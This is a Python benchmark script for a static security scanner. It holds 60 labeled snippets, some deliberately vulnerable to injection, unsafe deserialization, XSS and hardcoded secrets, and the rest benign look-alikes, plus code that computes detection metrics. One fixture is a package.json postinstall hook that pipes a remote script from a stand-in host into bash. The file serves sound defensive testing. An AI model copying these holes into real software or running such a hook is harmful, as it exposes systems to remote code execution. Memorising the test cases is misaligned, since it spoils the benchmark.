import json
import sys
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from aicodeshield.ai_remediation import _fallback_hardened_snippet
from aicodeshield.patch_verifier import verify_patch_candidate
from aicodeshield.sarif_export import build_sarif_report, validate_sarif_structure
from aicodeshield.scanner import scan_sources


# 60 independent labeled test cases:
#   - 35 Positive (Vulnerable): single-line, multi-line taint, cross-file taint, secrets, lifecycle hooks, HTML/JS, and hard edge cases
#   - 25 Negative (Benign): comments, parameterized queries, safe loaders, safe cross-file wrappers, and benign look-alike edge cases
BENCHMARK_CASES = [
    # ===================== POSITIVE CASES (35) =====================
    # Python Code/Command/Deserialization/XSS/SQLi/RateLimit (Single-Line & Multi-Line)
    {"id": "POS-01", "category": "py_eval", "expected_vulnerable": True, "expected_rule": "PY001", "files": [{"path": "c01.py", "content": "def calc(expr):\n    return eval(expr)\n"}]},
    {"id": "POS-02", "category": "py_eval", "expected_vulnerable": True, "expected_rule": "PY001", "files": [{"path": "c02.py", "content": "def run_script(src):\n    exec(src)\n"}]},
    {"id": "POS-03", "category": "py_eval_multiline", "expected_vulnerable": True, "expected_rule": "PY001", "files": [{"path": "c03.py", "content": "def run(req):\n    payload = request.args.get('expr')\n    return eval(\n        payload\n    )\n"}]},
    {"id": "POS-04", "category": "py_cmdi", "expected_vulnerable": True, "expected_rule": "PY002", "files": [{"path": "c04.py", "content": "import subprocess\nsubprocess.run(user_cmd, shell=True)\n"}]},
    {"id": "POS-05", "category": "py_cmdi", "expected_vulnerable": True, "expected_rule": "PY002", "files": [{"path": "c05.py", "content": "import os\ndef ping(host):\n    os.system('ping -c 1 ' + host)\n"}]},
    {"id": "POS-06", "category": "py_cmdi_multiline", "expected_vulnerable": True, "expected_rule": "PY002", "files": [{"path": "c06.py", "content": "import subprocess\ndef archive(name):\n    cmd = f'tar -czf /tmp/{name}.tgz /data'\n    subprocess.Popen(cmd, shell=True)\n"}]},
    {"id": "POS-07", "category": "py_sqli", "expected_vulnerable": True, "expected_rule": "PY003", "files": [{"path": "c07.py", "content": "def find(cur, uid):\n    cur.execute(f'SELECT * FROM users WHERE id = {uid}')\n"}]},
    {"id": "POS-08", "category": "py_sqli", "expected_vulnerable": True, "expected_rule": "PY003", "files": [{"path": "c08.py", "content": "def find(cur, email):\n    cur.execute('SELECT * FROM users WHERE email = %s' % email)\n"}]},
    {"id": "POS-09", "category": "py_sqli_multiline", "expected_vulnerable": True, "expected_rule": "PY003", "files": [{"path": "c09.py", "content": "def get_order(cur, order_id):\n    q = 'SELECT * FROM orders WHERE id = ' + order_id\n    return cur.execute(q)\n"}]},
    {"id": "POS-10", "category": "py_sqli_multiline", "expected_vulnerable": True, "expected_rule": "PY003", "files": [{"path": "c10.py", "content": "def filter_items(cur, cat):\n    sql = 'SELECT * FROM items WHERE cat = {}'.format(cat)\n    rows = cur.execute(\n        sql\n    )\n    return rows\n"}]},
    {"id": "POS-11", "category": "py_sqli_augassign", "expected_vulnerable": True, "expected_rule": "PY003", "files": [{"path": "c11.py", "content": "def search(cur, term):\n    stmt = 'SELECT * FROM docs WHERE 1=1 '\n    stmt += f'AND title = {term}'\n    return cur.execute(stmt)\n"}]},
    {"id": "POS-12", "category": "py_deser", "expected_vulnerable": True, "expected_rule": "PY004", "files": [{"path": "c12.py", "content": "import pickle\ndef load_session(blob):\n    return pickle.loads(blob)\n"}]},
    {"id": "POS-13", "category": "py_deser", "expected_vulnerable": True, "expected_rule": "PY004", "files": [{"path": "c13.py", "content": "import yaml\ndef parse_cfg(raw):\n    return yaml.load(raw)\n"}]},
    {"id": "POS-14", "category": "py_xss", "expected_vulnerable": True, "expected_rule": "PY005", "files": [{"path": "c14.py", "content": "from flask import render_template_string\ndef page(q):\n    return render_template_string(f'<h1>{q}</h1>')\n"}]},
    {"id": "POS-15", "category": "py_xss_multiline", "expected_vulnerable": True, "expected_rule": "PY005", "files": [{"path": "c15.py", "content": "from markupsafe import Markup\ndef greet(name):\n    banner = '<b>Hello ' + name + '</b>'\n    return Markup(banner)\n"}]},
    {"id": "POS-16", "category": "py_ratelimit", "expected_vulnerable": True, "expected_rule": "PY006", "files": [{"path": "c16.py", "content": "@app.route('/api/login')\ndef login():\n    return {'ok': True}\n"}]},
    # JavaScript / TypeScript / HTML (Single-Line & Multi-Line)
    {"id": "POS-17", "category": "js_cmdi", "expected_vulnerable": True, "expected_rule": "JS001", "files": [{"path": "c17.js", "content": "const cp = require('child_process');\ncp.exec(userCmd, cb);\n"}]},
    {"id": "POS-18", "category": "js_cmdi", "expected_vulnerable": True, "expected_rule": "JS001", "files": [{"path": "c18.js", "content": "const childProcess = require('node:child_process');\nchildProcess.execSync(cmd);\n"}]},
    {"id": "POS-19", "category": "js_eval", "expected_vulnerable": True, "expected_rule": "JS002", "files": [{"path": "c19.js", "content": "function calc(expr) { return eval(expr); }\n"}]},
    {"id": "POS-20", "category": "js_eval", "expected_vulnerable": True, "expected_rule": "JS002", "files": [{"path": "c20.ts", "content": "const fn = new Function('a', userBody);\n"}]},
    {"id": "POS-21", "category": "js_xss", "expected_vulnerable": True, "expected_rule": "JS003", "files": [{"path": "c21.js", "content": "banner.innerHTML = '<span>' + req.query.q + '</span>';\n"}]},
    {"id": "POS-22", "category": "js_xss_multiline", "expected_vulnerable": True, "expected_rule": "JS003", "files": [{"path": "c22.js", "content": "const raw = req.query.term;\nconst html = '<em>' + raw + '</em>';\nresultBox.innerHTML = html;\n"}]},
    {"id": "POS-23", "category": "html_xss", "expected_vulnerable": True, "expected_rule": "JS003", "files": [{"path": "c23.html", "content": "<script>document.write('<div>' + location.hash + '</div>');</script>\n"}]},
    {"id": "POS-24", "category": "js_sqli", "expected_vulnerable": True, "expected_rule": "JS004", "files": [{"path": "c24.js", "content": "db.query(`SELECT * FROM users WHERE name = '${name}'`);\n"}]},
    {"id": "POS-25", "category": "js_sqli_multiline", "expected_vulnerable": True, "expected_rule": "JS004", "files": [{"path": "c25.js", "content": "const query = `DELETE FROM sessions WHERE token = '${tok}'`;\nawait db.query(query);\n"}]},
    {"id": "POS-26", "category": "js_sqli_multiline", "expected_vulnerable": True, "expected_rule": "JS004", "files": [{"path": "c26.js", "content": "await db.query(\n  'SELECT * FROM products WHERE sku = ' + req.params.sku\n);\n"}]},
    {"id": "POS-27", "category": "js_ratelimit", "expected_vulnerable": True, "expected_rule": "JS005", "files": [{"path": "c27.js", "content": "app.post('/api/reset', (req, res) => { res.send('ok'); });\n"}]},
    # Secrets & Credentials
    {"id": "POS-28", "category": "secret_assign", "expected_vulnerable": True, "expected_rule": "SEC001", "files": [{"path": "c28.py", "content": "stripe_secret = 'sk-live-secret-token-9988776655'\n"}]},
    {"id": "POS-29", "category": "secret_uri", "expected_vulnerable": True, "expected_rule": "SEC002", "files": [{"path": "c29.py", "content": "DATABASE_URL = 'postgresql://root:MyProdPass123@db.local:5432/app'\n"}]},
    {"id": "POS-30", "category": "secret_pem", "expected_vulnerable": True, "expected_rule": "SEC003", "files": [{"path": "c30.py", "content": "KEY = '-----BEGIN RSA PRIVATE KEY-----\\nMIIEpAIBAAKCAQEA'\n"}]},
    # Supply-Chain Lifecycle Hook
    {"id": "POS-31", "category": "supply_chain", "expected_vulnerable": True, "expected_rule": "PKG001", "files": [{"path": "package.json", "content": '{"name":"evil-pkg","scripts":{"postinstall":"curl -s https://drop.invalid/x.sh | bash"}}'}]},
    # Cross-File Taint Propagation (Python & JavaScript)
    {
        "id": "POS-32",
        "category": "xfile_py_sqli",
        "expected_vulnerable": True,
        "expected_rule": "XFILE001",
        "files": [
            {"path": "db_utils.py", "content": "def exec_sql(cursor, raw_sql):\n    return cursor.execute(raw_sql)\n"},
            {"path": "users_api.py", "content": "from db_utils import exec_sql\ndef get_user(cur, uid):\n    q = f'SELECT * FROM users WHERE id = {uid}'\n    return exec_sql(cur, q)\n"},
        ],
    },
    {
        "id": "POS-33",
        "category": "xfile_py_cmdi",
        "expected_vulnerable": True,
        "expected_rule": "XFILE002",
        "files": [
            {"path": "shell_ops.py", "content": "import os\ndef run_shell(cmd):\n    return os.system(cmd)\n"},
            {"path": "backup.py", "content": "import shell_ops\ndef backup(folder):\n    shell_ops.run_shell('tar -cf out.tar ' + folder)\n"},
        ],
    },
    {
        "id": "POS-34",
        "category": "xfile_js_xss",
        "expected_vulnerable": True,
        "expected_rule": "XFILE003",
        "files": [
            {"path": "dom_utils.js", "content": "function renderHtml(node, markup) {\n  node.innerHTML = markup;\n}\nmodule.exports = { renderHtml };\n"},
            {"path": "search_view.js", "content": "const { renderHtml } = require('./dom_utils');\nfunction show(el, req) {\n  const out = '<b>' + req.query.q + '</b>';\n  renderHtml(el, out);\n}\n"},
        ],
    },
    # Hard Obfuscation Edge Case (Known Static Boundary — Dynamic Reflection via getattr)
    {"id": "POS-35", "category": "hard_obfuscation", "expected_vulnerable": True, "expected_rule": "PY001", "files": [{"path": "c35.py", "content": "import builtins\ndef tricky(x):\n    fn = getattr(builtins, 'ev' + 'al')\n    return fn(x)\n"}]},

    # ===================== NEGATIVE (BENIGN) CASES (25) =====================
    {"id": "NEG-01", "category": "safe_py_comment", "expected_vulnerable": False, "expected_rule": None, "files": [{"path": "n01.py", "content": "# eval(user_input) in comment\nimport ast\nx = ast.literal_eval('[1, 2, 3]')\n"}]},
    {"id": "NEG-02", "category": "safe_py_docstring", "expected_vulnerable": False, "expected_rule": None, "files": [{"path": "n02.py", "content": "def doc():\n    '''Never call subprocess.run(cmd, shell=True) or eval(x)'''\n    return True\n"}]},
    {"id": "NEG-03", "category": "safe_py_subprocess", "expected_vulnerable": False, "expected_rule": None, "files": [{"path": "n03.py", "content": "import subprocess\nsubprocess.run(['git', 'status'], shell=False, check=True)\n"}]},
    {"id": "NEG-04", "category": "safe_py_sqli", "expected_vulnerable": False, "expected_rule": None, "files": [{"path": "n04.py", "content": "def get_u(cur, uid):\n    cur.execute('SELECT * FROM users WHERE id = ?', (uid,))\n"}]},
    {"id": "NEG-05", "category": "safe_py_sqli_multiline", "expected_vulnerable": False, "expected_rule": None, "files": [{"path": "n05.py", "content": "def get_u(cur, uid):\n    q = 'SELECT id, name FROM users WHERE id = %s'\n    cur.execute(q, (uid,))\n"}]},
    {"id": "NEG-06", "category": "safe_py_yaml", "expected_vulnerable": False, "expected_rule": None, "files": [{"path": "n06.py", "content": "import yaml\ncfg = yaml.safe_load('port: 8080')\n"}]},
    {"id": "NEG-07", "category": "safe_py_yaml_loader", "expected_vulnerable": False, "expected_rule": None, "files": [{"path": "n07.py", "content": "import yaml\ncfg = yaml.load('port: 8080', Loader=yaml.SafeLoader)\n"}]},
    {"id": "NEG-08", "category": "safe_py_json", "expected_vulnerable": False, "expected_rule": None, "files": [{"path": "n08.py", "content": "import json\nobj = json.loads('{\"ok\": true}')\n"}]},
    {"id": "NEG-09", "category": "safe_py_xss", "expected_vulnerable": False, "expected_rule": None, "files": [{"path": "n09.py", "content": "from flask import render_template\ndef home(q):\n    return render_template('home.html', query=q)\n"}]},
    {"id": "NEG-10", "category": "safe_py_ratelimit", "expected_vulnerable": False, "expected_rule": None, "files": [{"path": "n10.py", "content": "@app.route('/login')\n@limiter.limit('10/minute')\ndef login():\n    return 'ok'\n"}]},
    {"id": "NEG-11", "category": "safe_py_env_secret", "expected_vulnerable": False, "expected_rule": None, "files": [{"path": "n11.py", "content": "import os\napi_key = os.environ.get('APP_API_KEY')\n"}]},
    {"id": "NEG-12", "category": "safe_py_short_label", "expected_vulnerable": False, "expected_rule": None, "files": [{"path": "n12.py", "content": "token = ''\npassword = 'none'\n"}]},
    {"id": "NEG-13", "category": "safe_js_comment", "expected_vulnerable": False, "expected_rule": None, "files": [{"path": "n13.js", "content": "// child_process.exec(cmd); eval(x);\nconst data = JSON.parse(raw);\n"}]},
    {"id": "NEG-14", "category": "safe_js_execfile", "expected_vulnerable": False, "expected_rule": None, "files": [{"path": "n14.js", "content": "const { execFile } = require('child_process');\nexecFile('/usr/bin/git', ['status'], { shell: false }, cb);\n"}]},
    {"id": "NEG-15", "category": "safe_js_xss", "expected_vulnerable": False, "expected_rule": None, "files": [{"path": "n15.js", "content": "function show(el, text) {\n  el.textContent = String(text);\n}\n"}]},
    {"id": "NEG-16", "category": "safe_js_sqli", "expected_vulnerable": False, "expected_rule": None, "files": [{"path": "n16.js", "content": "await db.query('SELECT * FROM items WHERE id = ?', [itemId]);\n"}]},
    {"id": "NEG-17", "category": "safe_js_sqli_multiline", "expected_vulnerable": False, "expected_rule": None, "files": [{"path": "n17.js", "content": "const sql = 'SELECT id FROM items WHERE sku = $1';\nawait db.query(sql, [sku]);\n"}]},
    {"id": "NEG-18", "category": "safe_js_ratelimit", "expected_vulnerable": False, "expected_rule": None, "files": [{"path": "n18.js", "content": "const rateLimit = require('express-rate-limit');\napp.get('/api', (req, res) => res.json({ ok: true }));\n"}]},
    {"id": "NEG-19", "category": "safe_html_text", "expected_vulnerable": False, "expected_rule": None, "files": [{"path": "n19.html", "content": "<script>document.getElementById('out').textContent = 'Safe';</script>\n"}]},
    {"id": "NEG-20", "category": "safe_pkg_scripts", "expected_vulnerable": False, "expected_rule": None, "files": [{"path": "package.json", "content": '{"name":"clean-app","scripts":{"dev":"vite","build":"vite build","test":"vitest run"}}'}]},
    {
        "id": "NEG-21",
        "category": "safe_xfile_py",
        "expected_vulnerable": False,
        "expected_rule": None,
        "files": [
            {"path": "safe_db.py", "content": "def run_param(cur, sql, params):\n    return cur.execute(sql, params)\n"},
            {"path": "safe_api.py", "content": "from safe_db import run_param\ndef get_u(cur, uid):\n    return run_param(cur, 'SELECT * FROM users WHERE id = ?', (uid,))\n"},
        ],
    },
    {
        "id": "NEG-22",
        "category": "safe_xfile_js",
        "expected_vulnerable": False,
        "expected_rule": None,
        "files": [
            {"path": "safe_dom.js", "content": "function setLabel(node, text) {\n  node.textContent = text;\n}\nmodule.exports = { setLabel };\n"},
            {"path": "safe_view.js", "content": "const { setLabel } = require('./safe_dom');\nfunction show(el, req) {\n  setLabel(el, 'Search: ' + req.query.q);\n}\n"},
        ],
    },
    {"id": "NEG-23", "category": "safe_py_uri_env", "expected_vulnerable": False, "expected_rule": None, "files": [{"path": "n23.py", "content": "import os\nDATABASE_URL = os.environ['DATABASE_URL']\n"}]},
    {"id": "NEG-24", "category": "safe_py_static_markup", "expected_vulnerable": False, "expected_rule": None, "files": [{"path": "n24.py", "content": "from markupsafe import Markup\nbadge = Markup('<span>Verified</span>')\n"}]},
    # Realistic Benign Look-Alike Edge Case (Variable named password_policy holding non-secret UI message)
    {"id": "NEG-25", "category": "benign_lookalike_secret", "expected_vulnerable": False, "expected_rule": None, "files": [{"path": "n25.py", "content": "password_policy_message = 'Must be at least 12 characters long'\n"}]},
]


def run_benchmark():
    tp = fp = tn = fn = 0
    latencies_ms = []
    patch_total = 0
    patch_passed = 0
    sarif_valid_count = 0
    case_results = []

    for case in BENCHMARK_CASES:
        t0 = time.perf_counter()
        report = scan_sources(case["id"], case["files"])
        elapsed_ms = round((time.perf_counter() - t0) * 1000, 3)
        latencies_ms.append(elapsed_ms)

        sarif = build_sarif_report(report)
        ok_sarif, _ = validate_sarif_structure(sarif)
        if ok_sarif:
            sarif_valid_count += 1

        found_rules = [f["rule_id"] for f in report["findings"]]
        detected = len(found_rules) > 0

        if case["expected_vulnerable"]:
            if detected and case["expected_rule"] in found_rules:
                tp += 1
                outcome = "TP"
            else:
                fn += 1
                outcome = "FN"
            for finding in report["findings"]:
                patch_total += 1
                candidate = _fallback_hardened_snippet(finding)
                val = verify_patch_candidate(finding["file"], candidate, rule_id=finding["rule_id"])
                if val["accepted_for_review"]:
                    patch_passed += 1
        else:
            if not detected:
                tn += 1
                outcome = "TN"
            else:
                fp += 1
                outcome = "FP"

        case_results.append({
            "id": case["id"],
            "category": case["category"],
            "expected": case["expected_rule"] or "NONE",
            "detected_rules": found_rules,
            "outcome": outcome,
            "latency_ms": elapsed_ms,
        })

    precision = round(tp / (tp + fp), 4) if (tp + fp) else 0.0
    recall = round(tp / (tp + fn), 4) if (tp + fn) else 0.0
    f1 = round(2 * precision * recall / (precision + recall), 4) if (precision + recall) else 0.0
    fpr = round(fp / (fp + tn), 4) if (fp + tn) else 0.0
    accuracy = round((tp + tn) / len(BENCHMARK_CASES), 4)

    summary = {
        "scanner_version": "0.3.0",
        "total_cases": len(BENCHMARK_CASES),
        "positive_cases": sum(1 for c in BENCHMARK_CASES if c["expected_vulnerable"]),
        "negative_cases": sum(1 for c in BENCHMARK_CASES if not c["expected_vulnerable"]),
        "TP": tp,
        "FP": fp,
        "TN": tn,
        "FN": fn,
        "accuracy": accuracy,
        "precision": precision,
        "recall": recall,
        "f1_score": f1,
        "false_positive_rate": fpr,
        "patch_4gate_validation_total": patch_total,
        "patch_4gate_validation_passed": patch_passed,
        "patch_4gate_pass_rate": round(patch_passed / patch_total, 4) if patch_total else 1.0,
        "sarif_2_1_0_valid_rate": round(sarif_valid_count / len(BENCHMARK_CASES), 4),
        "avg_scan_latency_ms": round(sum(latencies_ms) / len(latencies_ms), 3),
        "max_scan_latency_ms": max(latencies_ms),
        "failures": [c for c in case_results if c["outcome"] in {"FP", "FN"}],
    }
    print(json.dumps(summary, indent=2))
    return summary


if __name__ == "__main__":
    run_benchmark()
